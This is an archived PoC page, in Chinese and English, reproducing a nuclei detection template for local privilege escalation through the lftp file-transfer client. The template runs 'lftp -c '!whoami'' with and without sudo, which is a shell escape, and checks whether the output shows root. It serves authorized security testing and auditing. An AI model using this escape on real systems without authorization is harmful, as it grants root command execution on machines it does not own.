---
title: 'privesc-lftp: lftp - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: lftp
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-lftp.yaml
biupoc_url: https://poc.biu.life/ti/bjieHH4lz7SZIGfA4iS8inoxBlOqOG-uXM-u90x5SV9RXkIW5oInVcuxjTwDXBfTnDBfKW5fSH0B2Fbm2A
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-lftp.yaml
- https://mygit.osfipin.com/release/139076779
- https://gtfobins.github.io/gtfobins/lftp/
- https://github.com/projectdiscovery/nuclei-templates
- https://www.piwheels.org/logs/0000/1146/3624.txt
---

# privesc-lftp: lftp - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bjieHH4lz7SZIGfA4iS8inoxBlOqOG-uXM-u90x5SV9RXkIW5oInVcuxjTwDXBfTnDBfKW5fSH0B2Fbm2A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：lftp
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

lftp is a command-line file transfer program for Unix-like systems. It supports various protocols such as FTP, HTTP, SFTP, and FISH, and provides a range of features for file transfer and mirroring. lftp is known for its reliability and scriptability, making it a popular choice for automated file transfer tasks.

## PoC

```yaml
id: privesc-lftp

info:
  name: lftp - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    lftp is a command-line file transfer program for Unix-like systems. It supports various protocols such as FTP, HTTP, SFTP, and FISH, and provides a range of features for file transfer and mirroring. lftp is known for its reliability and scriptability, making it a popular choice for automated file transfer tasks.
  reference:
    - https://gtfobins.github.io/gtfobins/lftp/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,lftp,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      lftp -c '!whoami'

  - engine:
      - sh
      - bash
    source: |
      sudo lftp -c '!whoami'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 490a0046304402201810370fbdbb3958a0c2e5ee9d7d28d1109cfc1173f09156ab1cd51d34b1ae1c02201ee746ac8849197f3309e3200fd0ceaa344c2aec04366f38c6cf064b0da085f0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-lftp-lftp-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-lftp-lftp-privilege-escalation.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-lftp.yaml
- https://mygit.osfipin.com/release/139076779
- https://gtfobins.github.io/gtfobins/lftp/
- https://github.com/projectdiscovery/nuclei-templates
- https://www.piwheels.org/logs/0000/1146/3624.txt
